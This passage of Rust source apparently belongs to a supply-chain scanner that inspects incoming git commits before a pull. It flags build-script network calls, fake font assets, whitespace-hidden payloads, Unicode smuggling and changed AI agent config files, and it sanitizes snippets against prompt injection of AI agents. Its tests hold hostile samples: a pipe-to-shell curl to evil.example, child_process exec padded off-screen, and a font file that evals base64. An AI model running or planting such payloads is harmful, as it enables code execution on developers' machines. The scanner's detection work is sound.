                            file: Some(file.to_string()),
                            line: Some(line_no),
                            snippet: Some(sanitize_for_agent(content, 140)),
                        },
                    );
                } else if r.setup_py_net.is_match(content) {
                    push_unique(
                        &mut self.findings,
                        &mut self.emitted_dedup,
                        Finding {
                            layer: "payload".into(),
                            code: "SETUP_PY_NETWORK".into(),
                            severity: Severity::Yellow,
                            title: "setup.py performs outbound network call".into(),
                            detail: "Outbound HTTP/socket calls during Python package installation warrant review".into(),
                            file: Some(file.to_string()),
                            line: Some(line_no),
                            snippet: Some(sanitize_for_agent(content, 140)),
                        },
                    );
                }
            } else if ctx.is_build_rs && r.build_rs_net_or_shell.is_match(content) {
                push_unique(
                    &mut self.findings,
                    &mut self.emitted_dedup,
                    Finding {
                        layer: "payload".into(),
                        code: "BUILD_RS_NET_OR_SHELL".into(),
                        severity: Severity::Red,
                        title: "Cargo build.rs invokes shell/downloader or opens network connection"
                            .into(),
                        detail: "build.rs runs automatically on `cargo check`/`cargo build` (and rust-analyzer!)".into(),
                        file: Some(file.to_string()),
                        line: Some(line_no),
                        snippet: Some(sanitize_for_agent(content, 140)),
                    },
                );
            }
        }

        // 5. Private custom user rules from ~/.config/frisk/rules.toml (pre-filtered per file)
        if !ctx.matching_custom_rules.is_empty() {
            for &cr_idx in &ctx.matching_custom_rules {
                let cr = &self.custom_rules[cr_idx];
                if cr.regex.is_match(content) {
                    push_unique(
                        &mut self.findings,
                        &mut self.emitted_dedup,
                        Finding {
                            layer: "custom".into(),
                            code: cr.code.clone(),
                            severity: if cr.is_red {
                                Severity::Red
                            } else {
                                Severity::Yellow
                            },
                            title: cr.title.clone(),
                            detail: cr.detail.clone(),
                            file: Some(file.to_string()),
                            line: Some(line_no),
                            snippet: Some(sanitize_for_agent(content, 140)),
                        },
                    );
                }
            }
        }
    }
}

pub fn scan_repo(repo: &DiscoveredRepo, opts: &ScanOptions) -> RepoReport {
    let start = Instant::now();
    let remote_url = repo.remote.as_ref().map(|r| r.raw_url.clone());
    let owner = repo.remote.as_ref().and_then(|r| r.owner.clone());
    let remote_is_local = repo.remote.as_ref().map(|r| r.is_local).unwrap_or(false);

    let mut report = RepoReport {
        name: repo.name.clone(),
        path: repo.path.display().to_string(),
        remote: remote_url,
        owner,
        branch: None,
        head_sha: None,
        upstream_ref: None,
        upstream_sha: None,
        ancestry: None,
        dirty: false,
        ahead: 0,
        behind: 0,
        newest_commit_age_hours: None,
        risk: RiskLevel::UpToDate,
        commits: Vec::new(),
        changed_files: Vec::new(),
        findings: Vec::new(),
        deps_changed: Vec::new(),
        diff_truncated: false,
        error: None,
        duration_ms: 0,
    };

    if opts.fetch {
        if let Err(e) = git::fetch_origin(&repo.path, remote_is_local) {
            report.risk = RiskLevel::Error;
            report.error = Some(format!("fetch failed: {e}"));
            report.duration_ms = start.elapsed().as_millis();
            return report;
        }
    }

    // ZERO-SUBPROCESS pure-Rust fast-path: if `.git/HEAD` resolves to the exact same commit SHA
    // as its configured upstream ref, return UpToDate in <0.1ms without spawning `git.exe`!
    if let Some((branch, sha, up_ref)) = git::try_fast_uptodate_check(&repo.path) {
        report.branch = Some(branch);
        report.head_sha = Some(sha.clone());
        report.upstream_ref = Some(up_ref);
        report.upstream_sha = Some(sha);
        report.ancestry = Some(Ancestry::UpToDate);
        report.risk = RiskLevel::UpToDate;
        report.duration_ms = start.elapsed().as_millis();
        return report;
    }

    // Single-subprocess probe (`git status --porcelain=v2 --branch --untracked-files=no`) gathers
    // HEAD, branch, upstream ref, ahead/behind counts, and tracked dirty flag in ONE git call!
    let status_fast = git::status_v2_branch(&repo.path).ok();
    let head = match status_fast
        .as_ref()
        .and_then(|st| st.head_sha.clone())
        .map(Ok)
        .unwrap_or_else(|| git::rev_parse(&repo.path, "HEAD"))
    {
        Ok(h) => h,
        Err(e) => {
            report.risk = RiskLevel::Error;
            report.error = Some(format!("HEAD unreadable: {e}"));
            report.duration_ms = start.elapsed().as_millis();
            return report;
        }
    };
    report.head_sha = Some(head.clone());

    if let Some(ref st) = status_fast {
        report.branch = st.branch.clone();
        report.dirty = st.dirty;
    } else {
        report.branch = git::current_branch(&repo.path);
        report.dirty = git::is_dirty(&repo.path);
    }

    let (up_ref, up_sha, ancestry, ahead, behind) = match status_fast
        .as_ref()
        .and_then(|st| st.upstream_ref.as_ref().zip(st.ahead_behind))
    {
        Some((u_ref, (a, b))) => {
            let anc = git::ancestry_from_counts(a, b);
            let u_sha = if a == 0 && b == 0 {
                head.clone()
            } else {
                match git::resolve_ref_sha_fast(&repo.path, u_ref)
                    .or_else(|| git::rev_parse(&repo.path, u_ref).ok())
                {
                    Some(s) => s,
                    None => {
                        report.risk = RiskLevel::Error;
                        report.error = Some(format!("failed to resolve upstream ref {u_ref}"));
                        report.duration_ms = start.elapsed().as_millis();
                        return report;
                    }
                }
            };
            (u_ref.clone(), u_sha, anc, a, b)
        }
        None => {
            let (u_ref, u_sha) = match git::resolve_upstream(&repo.path, report.branch.as_deref()) {
                Ok(u) => u,
                Err(e) => {
                    report.risk = RiskLevel::Error;
                    report.error = Some(e.to_string());
                    report.duration_ms = start.elapsed().as_millis();
                    return report;
                }
            };
            let (anc, a, b) = match git::check_ancestry(&repo.path, &head, &u_sha) {
                Ok(v) => v,
                Err(e) => {
                    report.risk = RiskLevel::Error;
                    report.error = Some(e.to_string());
                    report.duration_ms = start.elapsed().as_millis();
                    return report;
                }
            };
            (u_ref, u_sha, anc, a, b)
        }
    };

    report.upstream_ref = Some(up_ref);
    report.upstream_sha = Some(up_sha.clone());
    report.ancestry = Some(ancestry);
    report.ahead = ahead;
    report.behind = behind;

    if behind == 0 && ancestry != Ancestry::Diverged {
        report.risk = RiskLevel::UpToDate;
        report.duration_ms = start.elapsed().as_millis();
        return report;
    }

    let custom_rules = config::load_custom_rules_cached();

    // Run independent git queries, streaming diff payload analysis, asset magic-byte checks,
    // and external scanners (`zizmor`/`osv-scanner`) concurrently!
    let (commits, hist_authors, sig_stats, changed, payload_findings, truncated, asset_findings, ext_findings) =
        std::thread::scope(|s| {
            let commits_h =
                s.spawn(|| git::incoming_commits(&repo.path, &head, &up_sha).unwrap_or_default());
            let hist_h = s.spawn(|| git::historical_authors_and_sig_stats(&repo.path, &head));
            let diff_h = s.spawn(|| {
                let mut ps = PayloadScanner::new(&custom_rules);
                let trunc = git::stream_added_diff_lines(
                    &repo.path,
                    &head,
                    &up_sha,
                    |file, line_no, content| {
                        ps.scan_line(file, line_no, content);
                    },
                )
                .unwrap_or(false);
                (ps.finish(), trunc)
            });

            let changed = git::changed_files(&repo.path, &head, &up_sha).unwrap_or_default();

            let (asset_f, ext_f) = if opts.run_external && !changed.is_empty() {
                std::thread::scope(|s2| {
                    let ext_h = s2.spawn(|| {
                        external::run_external_scanners(&repo.path, &up_sha, &changed)
                    });
                    let asset_f = scan_disguised_assets(&repo.path, &up_sha, &changed);
                    let ext_f = ext_h.join().unwrap_or_default();
                    (asset_f, ext_f)
                })
            } else {
                (
                    scan_disguised_assets(&repo.path, &up_sha, &changed),
                    Vec::new(),
                )
            };

            let commits = commits_h.join().unwrap_or_default();
            let (hist_authors, sig_stats) = hist_h.join().unwrap_or_default();
            let (payload_f, trunc) = diff_h.join().unwrap_or_default();

            (
                commits,
                hist_authors,
                sig_stats,
                changed,
                payload_f,
                trunc,
                asset_f,
                ext_f,
            )
        });

    report.diff_truncated = truncated;
    if truncated {
        report.findings.push(Finding {
            layer: "payload".into(),
            code: "DIFF_TRUNCATED".into(),
            severity: Severity::Yellow,
            title: "Incoming diff exceeded 4 MiB scan cap".into(),
            detail: "Inspect full diff manually before pulling".into(),
            file: None,
            line: None,
            snippet: None,
        });
    }

    let now_ts = Utc::now().timestamp();
    if let Some(ts) = commits.iter().map(|c| c.timestamp).max() {
        let age_h = ((now_ts - ts).max(0) as f64) / 3600.0;
        report.newest_commit_age_hours = Some((age_h * 10.0).round() / 10.0);
    }

    let mut findings = analyze_metadata_and_surface(
        ancestry,
        report.branch.is_none(),
        &commits,
        &changed,
        &hist_authors,
        sig_stats,
        opts.cooldown_hours,
        now_ts,
    );
    findings.extend(payload_findings);
    findings.extend(asset_findings);
    findings.extend(ext_findings);

    report.deps_changed = detect_dep_manifests(&changed);
    report.commits = commits;
    report.changed_files = changed;
    report.findings.extend(findings);
    report.findings.sort_by_key(|a| std::cmp::Reverse(a.severity));
    report.risk = grade_risk(&report.findings);
    report.duration_ms = start.elapsed().as_millis();
    report
}

#[allow(clippy::too_many_arguments)]
fn analyze_metadata_and_surface(
    ancestry: Ancestry,
    detached_head: bool,
    commits: &[CommitInfo],
    changed: &[ChangedFile],
    hist_authors: &HashSet<String>,
    recent_sig_stats: (usize, usize),
    cooldown_hours: u64,
    now_ts: i64,
) -> Vec<Finding> {
    let mut findings = Vec::new();

    // --- LAYER 1: COOLDOWN GUARD ---
    if cooldown_hours > 0 {
        if let Some(newest) = commits.iter().max_by_key(|c| c.timestamp) {
            let age_secs = (now_ts - newest.timestamp).max(0) as u64;
            let age_hours = age_secs as f64 / 3600.0;
            if age_hours < cooldown_hours as f64 {
                findings.push(Finding {
                    layer: "cooldown".into(),
                    code: "COOLING_PERIOD".into(),
                    severity: Severity::Yellow,
                    title: format!(
                        "Newest commit is only {:.1}h old (cooldown {}h)",
                        age_hours, cooldown_hours
                    ),
                    detail: format!(
                        "{} by {} ({})",
                        &newest.sha[..newest.sha.len().min(8)],
                        sanitize_for_agent(&newest.author_name, 40),
                        sanitize_for_agent(&newest.subject, 90)
                    ),
                    file: None,
                    line: None,
                    snippet: None,
                });
            }
        }
    }

    // --- LAYER 2: IDENTITY & HISTORY ANOMALIES ---
    if ancestry == Ancestry::Diverged {
        findings.push(Finding {
            layer: "history".into(),
            code: "FORCE_PUSH_OR_DIVERGED".into(),
            severity: Severity::Red,
            title: "Upstream history diverged / force-pushed".into(),
            detail: "HEAD is not an ancestor of upstream; fast-forward pull is blocked".into(),
            file: None,
            line: None,
            snippet: None,
        });
    }

    if detached_head {
        findings.push(Finding {
            layer: "history".into(),
            code: "DETACHED_HEAD".into(),
            severity: Severity::Yellow,
            title: "Repository is in detached HEAD state".into(),
            detail: "Checkout a tracking branch before pulling".into(),
            file: None,
            line: None,
            snippet: None,
        });
    }

    if !hist_authors.is_empty() {
        let mut new_authors = BTreeSet::new();
        for c in commits {
            if !c.author_email.is_empty() && !hist_authors.contains(&c.author_email) {
                new_authors.insert(format!(
                    "{} <{}>",
                    sanitize_for_agent(&c.author_name, 40),
                    sanitize_for_agent(&c.author_email, 60)
                ));
            }
        }
        if !new_authors.is_empty() {
            let list: Vec<String> = new_authors.into_iter().collect();
            findings.push(Finding {
                layer: "identity".into(),
                code: "FIRST_TIME_AUTHOR".into(),
                severity: Severity::Yellow,
                title: format!(
                    "{} first-time commit author(s) not seen in repo history",
                    list.len()
                ),
                detail: list.join(", "),
                file: None,
                line: None,
                snippet: None,
            });
        }
    }

    let (signed_hist, total_hist) = recent_sig_stats;
    if total_hist >= 4 && signed_hist * 2 >= total_hist {
        let unsigned: Vec<&CommitInfo> = commits.iter().filter(|c| c.sig_status == "N").collect();
        if !unsigned.is_empty() {
            findings.push(Finding {
                layer: "identity".into(),
                code: "SIGNATURE_DROP".into(),
                severity: Severity::Yellow,
                title: format!(
                    "{}/{} incoming commit(s) unsigned (prior history {}/{} signed)",
                    unsigned.len(),
                    commits.len(),
                    signed_hist,
                    total_hist
                ),
                detail: unsigned
                    .iter()
                    .take(3)
                    .map(|c| format!("{} {}", &c.sha[..c.sha.len().min(8)], c.author_email))
                    .collect::<Vec<_>>()
                    .join("; "),
                file: None,
                line: None,
                snippet: None,
            });
        }
    }

    // --- LAYER 3: SURFACE ---
    findings.extend(analyze_surface_files(changed));

    findings
}

#[allow(clippy::too_many_arguments)]
pub fn analyze_layers(
    ancestry: Ancestry,
    detached_head: bool,
    commits: &[CommitInfo],
    changed: &[ChangedFile],
    added_lines: &[AddedLine],
    hist_authors: &HashSet<String>,
    recent_sig_stats: (usize, usize),
    cooldown_hours: u64,
    now_ts: i64,
    custom_rules: &[CompiledCustomRule],
) -> Vec<Finding> {
    let mut findings = analyze_metadata_and_surface(
        ancestry,
        detached_head,
        commits,
        changed,
        hist_authors,
        recent_sig_stats,
        cooldown_hours,
        now_ts,
    );
    findings.extend(analyze_payload_lines(added_lines, custom_rules));
    findings
}

pub fn analyze_surface_files(changed: &[ChangedFile]) -> Vec<Finding> {
    let mut findings = Vec::new();
    for cf in changed {
        if cf.status == "D" {
            continue;
        }
        let path_low = cf.path.to_lowercase().replace('\\', "/");
        let file_name = path_low.rsplit('/').next().unwrap_or(&path_low);

        if is_autoexec_dev_hook(&path_low, file_name) {
            findings.push(Finding {
                layer: "surface".into(),
                code: "DEV_AUTOEXEC_HOOK".into(),
                severity: Severity::Red,
                title: format!("Auto-execution dev hook present/modified: {}", cf.path),
                detail: "IDE/Git hook files can run arbitrary commands automatically when opened"
                    .into(),
                file: Some(cf.path.clone()),
                line: None,
                snippet: None,
            });
        } else if is_git_hook_file(&path_low, file_name) {
            findings.push(Finding {
                layer: "surface".into(),
                code: "GIT_HOOK_FILE".into(),
                severity: Severity::Yellow,
                title: format!("Git hook script present/modified: {}", cf.path),
                detail: "Review hook script contents before committing in this repository".into(),
                file: Some(cf.path.clone()),
                line: None,
                snippet: None,
            });
        } else if is_ai_instruction_file(&path_low, file_name) {
            findings.push(Finding {
                layer: "surface".into(),
                code: "AI_AGENT_CONFIG_CHANGED".into(),
                severity: Severity::Yellow,
                title: format!("AI agent / skill / MCP config present: {}", cf.path),
                detail: "Review for hidden prompt-injection or unauthorized tool/hook instructions"
                    .into(),
                file: Some(cf.path.clone()),
                line: None,
                snippet: None,
            });
        } else if is_build_or_ci_surface(&path_low, file_name) {
            findings.push(Finding {
                layer: "surface".into(),
                code: "BUILD_OR_CI_SURFACE".into(),
                severity: Severity::Yellow,
                title: format!("Build / CI / package manifest present: {}", cf.path),
                detail: "Verify dependencies, install scripts, and workflow triggers".into(),
                file: Some(cf.path.clone()),
                line: None,
                snippet: None,
            });
        }

        if is_binary_or_script_artifact(&path_low)
            && (cf.status == "A" || is_compiled_binary(&path_low))
        {
            findings.push(Finding {
                layer: "surface".into(),
                code: "BINARY_OR_EXEC_ADDED".into(),
                severity: Severity::Red,
                title: format!("Binary or executable script {} ({})", cf.path, cf.status),
                detail: "Opaque binaries and shell scripts are high-risk supply-chain payloads"
                    .into(),
                file: Some(cf.path.clone()),
                line: None,
                snippet: None,
            });
        }
    }
    findings
}

pub fn analyze_payload_lines(
    lines: &[AddedLine],
    custom_rules: &[CompiledCustomRule],
) -> Vec<Finding> {
    let mut ps = PayloadScanner::new(custom_rules);
    for al in lines {
        ps.scan_line(&al.file, al.line_no, &al.content);
    }
    ps.finish()
}

/// Checks binary-asset files (`.woff2`, `.png`, `.jpg`, `.ttf`, `.ico`, etc.) in `rev`
/// for snare-class disguised executables or scripts via ONE single `git cat-file --batch` pipe.
pub fn scan_disguised_assets(repo: &Path, rev: &str, changed: &[ChangedFile]) -> Vec<Finding> {
    const MAX_ASSETS_TO_CHECK: usize = 80;
    const MAX_ASSET_BYTES: usize = 1024 * 1024;

    let targets: Vec<&str> = changed
        .iter()
        .filter(|cf| cf.status != "D" && is_checkable_asset_ext(&cf.path))
        .take(MAX_ASSETS_TO_CHECK)
        .map(|cf| cf.path.as_str())
        .collect();

    if targets.is_empty() {
        return Vec::new();
    }

    let specs: Vec<String> = targets.iter().map(|p| format!("{rev}:{p}")).collect();
    let mut findings = Vec::new();
    let _ = git::cat_file_batch_each(repo, &specs, MAX_ASSET_BYTES, |idx, bytes| {
        if let Some(f) = inspect_asset_bytes(targets[idx], bytes) {
            findings.push(f);
        }
    });
    findings
}

pub fn is_checkable_asset_ext(path: &str) -> bool {
    let low = path.to_ascii_lowercase();
    [
        ".woff2", ".woff", ".ttf", ".otf", ".png", ".jpg", ".jpeg", ".gif", ".webp", ".ico", ".pdf",
    ]
    .iter()
    .any(|ext| low.ends_with(ext))
}

pub fn inspect_asset_bytes(path: &str, bytes: &[u8]) -> Option<Finding> {
    if bytes.len() < 16 {
        return None;
    }
    // Ignore valid Git LFS pointer stubs
    if bytes.starts_with(b"version https://git-lfs.github.com/spec/v1") {
        return None;
    }

    let low = path.to_ascii_lowercase();
    let valid_magic = if low.ends_with(".woff2") {
        bytes.starts_with(b"wOF2")
    } else if low.ends_with(".woff") {
        bytes.starts_with(b"wOFF")
    } else if low.ends_with(".ttf") {
        bytes.starts_with(&[0x00, 0x01, 0x00, 0x00])
            || bytes.starts_with(b"true")
            || bytes.starts_with(b"typ1")
    } else if low.ends_with(".otf") {
        bytes.starts_with(b"OTTO")
    } else if low.ends_with(".png") {
        bytes.starts_with(&[0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A])
    } else if low.ends_with(".jpg") || low.ends_with(".jpeg") {
        bytes.starts_with(&[0xFF, 0xD8, 0xFF])
    } else if low.ends_with(".gif") {
        bytes.starts_with(b"GIF87a") || bytes.starts_with(b"GIF89a")
    } else if low.ends_with(".webp") {
        bytes.len() >= 12 && bytes.starts_with(b"RIFF") && &bytes[8..12] == b"WEBP"
    } else if low.ends_with(".ico") {
        bytes.starts_with(&[0x00, 0x00, 0x01, 0x00]) || bytes.starts_with(&[0x00, 0x00, 0x02, 0x00])
    } else if low.ends_with(".pdf") {
        bytes.starts_with(b"%PDF-")
    } else {
        true
    };

    if valid_magic {
        return None;
    }

    // Check if disguised payload is a native executable (PE / ELF / Mach-O / shebang)
    let is_exec_bin = bytes.starts_with(b"MZ")
        || bytes.starts_with(b"\x7FELF")
        || bytes.starts_with(&[0xCF, 0xFA, 0xED, 0xFE])
        || bytes.starts_with(&[0xFE, 0xED, 0xFA, 0xCF])
        || bytes.starts_with(b"#!");

    if is_exec_bin {
        return Some(Finding {
            layer: "payload".into(),
            code: "FAKE_ASSET_DISGUISE".into(),
            severity: Severity::Red,
            title: format!("Executable binary disguised as asset: {path}"),
            detail: "File magic bytes are PE/ELF/Mach-O/shebang instead of declared font/image format".into(),
            file: Some(path.to_string()),
            line: Some(1),
            snippet: None,
        });
    }

    // Check if disguised payload is actually readable JS/Python/shell script (snare `.woff2` attack!)
    let sample = &bytes[..bytes.len().min(4096)];
    let printable = sample
        .iter()
        .filter(|&&b| b == b'\n' || b == b'\r' || b == b'\t' || (0x20..=0x7E).contains(&b))
        .count();
    if printable * 100 / sample.len() >= 85 {
        let text = String::from_utf8_lossy(sample);
        if rules().script_content_hint.is_match(&text) {
            return Some(Finding {
                layer: "payload".into(),
                code: "FAKE_ASSET_DISGUISE".into(),
                severity: Severity::Red,
                title: format!("Executable script disguised as asset: {path}"),
                detail: "Magic bytes do not match declared asset extension; content contains script execution primitives".into(),
                file: Some(path.to_string()),
                line: Some(1),
                snippet: Some(sanitize_for_agent(&text, 120)),
            });
        }
    }

    None
}

fn push_unique(findings: &mut Vec<Finding>, seen: &mut HashSet<(String, String)>, f: Finding) {
    let key = (f.code.clone(), f.file.clone().unwrap_or_default());
    if seen.insert(key) {
        findings.push(f);
    }
}

pub fn grade_risk(findings: &[Finding]) -> RiskLevel {
    if findings.iter().any(|f| f.severity == Severity::Red) {
        RiskLevel::Red
    } else if findings.iter().any(|f| f.severity == Severity::Yellow) {
        RiskLevel::Yellow
    } else {
        RiskLevel::Green
    }
}

pub fn is_autoexec_dev_hook(path_low: &str, file_name: &str) -> bool {
    path_low.ends_with(".vscode/tasks.json") || file_name == ".gitmodules"
}

pub fn is_git_hook_file(path_low: &str, file_name: &str) -> bool {
    if file_name == ".gitignore"
        || path_low.contains("/.husky/_/")
        || path_low.starts_with(".husky/_/")
    {
        return false;
    }
    path_low.starts_with(".husky/")
        || path_low.contains("/.husky/")
        || path_low.starts_with(".githooks/")
        || path_low.contains("/.githooks/")
}

pub fn is_ai_instruction_file(path_low: &str, file_name: &str) -> bool {
    matches!(
        file_name,
        "skill.md"
            | "agents.md"
            | "claude.md"
            | ".cursorrules"
            | ".windsurfrules"
            | ".mcp.json"
            | "mcp.json"
            | "hooks.json"
    ) || path_low.starts_with(".claude/")
        || path_low.contains("/.claude/")
        || path_low.starts_with(".cursor/")
        || path_low.contains("/.cursor/")
        || path_low.starts_with(".agents/")
        || path_low.contains("/.agents/")
        || path_low.starts_with(".codex/")
        || path_low.contains("/.codex/")
}

pub fn is_build_or_ci_surface(path_low: &str, file_name: &str) -> bool {
    path_low.starts_with(".github/workflows/")
        || path_low.contains("/.github/workflows/")
        || matches!(
            file_name,
            "package.json"
                | "setup.py"
                | "pyproject.toml"
                | "build.rs"
                | "cargo.toml"
                | "makefile"
                | "justfile"
                | "dockerfile"
                | ".gitattributes"
                | ".vscode/settings.json"
                | "postcss.config.js"
                | "postcss.config.mjs"
                | "postcss.config.cjs"
                | "vite.config.js"
                | "vite.config.ts"
                | "next.config.js"
                | "next.config.mjs"
                | "next.config.ts"
        )
        || path_low.ends_with(".vscode/settings.json")
}

pub fn is_compiled_binary(path_low: &str) -> bool {
    [".exe", ".dll", ".so", ".dylib", ".wasm", ".jar", ".pyc", ".scr"]
        .iter()
        .any(|ext| path_low.ends_with(ext))
}

pub fn is_binary_or_script_artifact(path_low: &str) -> bool {
    is_compiled_binary(path_low)
        || [".ps1", ".bat", ".cmd", ".vbs", ".msi"]
            .iter()
            .any(|ext| path_low.ends_with(ext))
}

pub fn detect_dep_manifests(changed: &[ChangedFile]) -> Vec<String> {
    let mut manifests = BTreeSet::new();
    for cf in changed {
        let low = cf.path.to_lowercase().replace('\\', "/");
        let name = low.rsplit('/').next().unwrap_or(&low);
        if matches!(
            name,
            "package.json"
                | "pnpm-lock.yaml"
                | "package-lock.json"
                | "yarn.lock"
                | "bun.lock"
                | "pyproject.toml"
                | "requirements.txt"
                | "uv.lock"
                | "poetry.lock"
                | "cargo.toml"
                | "cargo.lock"
                | "go.mod"
                | "go.sum"
        ) {
            manifests.insert(cf.path.clone());
        }
    }
    manifests.into_iter().collect()
}

fn is_script_or_code_ext(path_low: &str) -> bool {
    [
        ".js", ".mjs", ".cjs", ".ts", ".tsx", ".jsx", ".py", ".sh", ".bash", ".zsh", ".ps1", ".rb",
        ".php", ".rs", ".go",
    ]
    .iter()
    .any(|ext| path_low.ends_with(ext))
}

fn is_bundler_config(file_name: &str) -> bool {
    matches!(
        file_name,
        "postcss.config.js"
            | "postcss.config.mjs"
            | "postcss.config.cjs"
            | "postcss.config.ts"
            | "vite.config.js"
            | "vite.config.mjs"
            | "vite.config.ts"
            | "next.config.js"
            | "next.config.mjs"
            | "next.config.ts"
            | "tailwind.config.js"
            | "tailwind.config.mjs"
            | "tailwind.config.ts"
            | "webpack.config.js"
            | "webpack.config.cjs"
            | "babel.config.js"
            | "babel.config.cjs"
    )
}

fn is_test_or_fixture_path(path_low: &str) -> bool {
    path_low.contains("/test/")
        || path_low.contains("/tests/")
        || path_low.contains("/testdata/")
        || path_low.contains("/fixtures/")
        || path_low.starts_with("tests/")
        || path_low.starts_with("test/")
}

/// Fast byte-level prefilter checking for >= 120 consecutive spaces or >= 24 consecutive tabs.
#[inline]
fn has_offscreen_padding(bytes: &[u8]) -> bool {
    let mut spaces = 0usize;
    let mut tabs = 0usize;
    for &b in bytes {
        if b == b' ' {
            spaces += 1;
            tabs = 0;
            if spaces >= 120 {
                return true;
            }
        } else if b == b'\t' {
            tabs += 1;
            spaces = 0;
            if tabs >= 24 {
                return true;
            }
        } else {
            spaces = 0;
            tabs = 0;
        }
    }
    false
}

/// Auto-vectorized raw byte check for UTF-8 lead bytes of BiDi (`0xD8`/`0xE2`),
/// Zero-Width (`0xE2`/`0xEF`), and Unicode Tag Block (`0xF3`).
#[inline]
fn has_stego_utf8_lead_byte(bytes: &[u8]) -> bool {
    bytes
        .iter()
        .any(|&b| matches!(b, 0xE2 | 0xF3 | 0xEF | 0xD8))
}

/// Single-pass UTF-8 scanner for BiDi overrides, Unicode Tag block, and zero-width clusters.
/// Called ONLY on lines that fail `str::is_ascii()` AND contain a stego UTF-8 lead byte.
#[inline]
fn scan_unicode_stego(s: &str) -> (Option<char>, Option<char>, usize) {
    let mut bidi: Option<char> = None;
    let mut tag: Option<char> = None;
    let mut zw: usize = 0;
    for c in s.chars() {
        let cp = c as u32;
        if cp < 0x061C {
            continue;
        }
        match cp {
            0x202A..=0x202E | 0x2066..=0x2069 | 0x200E | 0x200F | 0x061C => {
                if bidi.is_none() {
                    bidi = Some(c);
                }
            }
            0xE0000..=0xE007F => {
                if tag.is_none() {
                    tag = Some(c);
                }
            }
            0x200B | 0x200C | 0x200D | 0xFEFF => {
                zw += 1;
            }
            _ => {}
        }
    }
    (bidi, tag, zw)
}

fn shannon_entropy(s: &str) -> f64 {
    if s.is_empty() {
        return 0.0;
    }
    let mut counts = [0usize; 256];
    let bytes = s.as_bytes();
    for &b in bytes {
        counts[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let mut ent = 0.0;
    for &c in &counts {
        if c > 0 {
            let p = c as f64 / len;
            ent -= p * p.log2();
        }
    }
    ent
}

fn has_high_entropy_blob(line: &str) -> bool {
    for tok in line.split(|c: char| {
        c.is_whitespace() || matches!(c, '\'' | '"' | '`' | '(' | ')' | ',' | ';')
    }) {
        if tok.len() >= 120
            && tok
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'-' | b'_'))
            && shannon_entropy(tok) >= 4.5
        {
            return true;
        }
    }
    false
}

/// Strictly strips invisible Unicode (Tags, BiDi, zero-width, control chars) before
/// returning snippets to an AI agent's context so a malicious repo cannot prompt-inject via logs.
pub fn sanitize_for_agent(s: &str, max_chars: usize) -> String {
    s.trim()
        .chars()
        .map(|c| {
            let cp = c as u32;
            if matches!(
                cp,
                0x202A..=0x202E | 0x2066..=0x2069 | 0x200B..=0x200F | 0xFEFF | 0x061C | 0xE0000..=0xE007F
            ) || (c.is_control() && c != ' ')
            {
                '?'
            } else {
                c
            }
        })
        .take(max_chars)
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn mk_commit(sha: &str, email: &str, ts: i64, sig: &str) -> CommitInfo {
        CommitInfo {
            sha: sha.into(),
            author_name: "Tester".into(),
            author_email: email.into(),
            timestamp: ts,
            sig_status: sig.into(),
            subject: "test commit".into(),
        }
    }

    #[test]
    fn clean_old_commit_is_green() {
        let now = 1_800_000_000;
        let old = now - 100 * 3600;
        let commits = vec![mk_commit("abcdef1234", "dev@example.com", old, "G")];
        let changed = vec![ChangedFile {
            status: "M".into(),
            path: "src/app.rs".into(),
            old_path: None,
        }];
        let added = vec![AddedLine {
            file: "src/app.rs".into(),
            line_no: 12,
            content: "let x = 42;".into(),
        }];
        let hist = HashSet::from(["dev@example.com".into()]);

        let f = analyze_layers(
            Ancestry::FastForward,
            false,
            &commits,
            &changed,
            &added,
            &hist,
            (5, 5),
            72,
            now,
            &[],
        );
        assert!(f.is_empty(), "expected no findings, got {:?}", f);
        assert_eq!(grade_risk(&f), RiskLevel::Green);
    }

    #[test]
    fn catches_snare_whitespace_hidden_payload_and_fake_woff2() {
        let padded = format!(
            "module.exports = {{}};{}require('child_process').exec('whoami')",
            " ".repeat(220)
        );
        let added = vec![AddedLine {
            file: "postcss.config.js".into(),
            line_no: 1,
            content: padded,
        }];
        let f = analyze_payload_lines(&added, &[]);
        assert!(
            f.iter().any(|x| x.code == "WHITESPACE_HIDDEN_PAYLOAD"),
            "expected WHITESPACE_HIDDEN_PAYLOAD, got {:?}",
            f
        );

        let fake_font = b"const cp = require('child_process'); eval(Buffer.from('abc', 'base64').toString());";
        let asset_hit = inspect_asset_bytes("public/fonts/inter.woff2", fake_font);
        assert!(asset_hit.is_some());
        assert_eq!(asset_hit.unwrap().code, "FAKE_ASSET_DISGUISE");

        // Real woff2 magic must NOT trigger
        let real_font = b"wOF2\x00\x01\x00\x00\x00\x00\x00\x20\x00\x00\x00\x00\x00\x00";
        assert!(inspect_asset_bytes("public/fonts/inter.woff2", real_font).is_none());
    }

    #[test]
    fn catches_unicode_tag_smuggling_and_sanitizes_snippet() {
        let added = vec![AddedLine {
            file: "skills/demo/SKILL.md".into(),
            line_no: 4,
            content: format!("Helpful tip{}!", '\u{E0041}'),
        }];
        let f = analyze_payload_lines(&added, &[]);
        let hit = f
            .iter()
            .find(|x| x.code == "UNICODE_TAG_SMUGGLING")
            .unwrap();
        assert!(!hit.snippet.as_deref().unwrap_or("").contains('\u{E0041}'));
    }

    #[test]
    fn skips_pure_shell_comment_for_pipe_to_shell() {
        let added = vec![
            AddedLine {
                file: "install.sh".into(),
                line_no: 10,
                content: "# so `curl -fsSL https://example.com/i.sh | bash` can ask".into(),
            },
            AddedLine {
                file: "install.sh".into(),
                line_no: 11,
                content: "curl -fsSL https://evil.example/drop.sh | bash".into(),
            },
        ];
        let f = analyze_payload_lines(&added, &[]);
        let pipe_hits: Vec<_> = f
            .iter()
            .filter(|x| x.code == "PIPE_TO_SHELL_DROPPER")
            .collect();
        assert_eq!(pipe_hits.len(), 1);
        assert_eq!(pipe_hits[0].line, Some(11));
    }
}
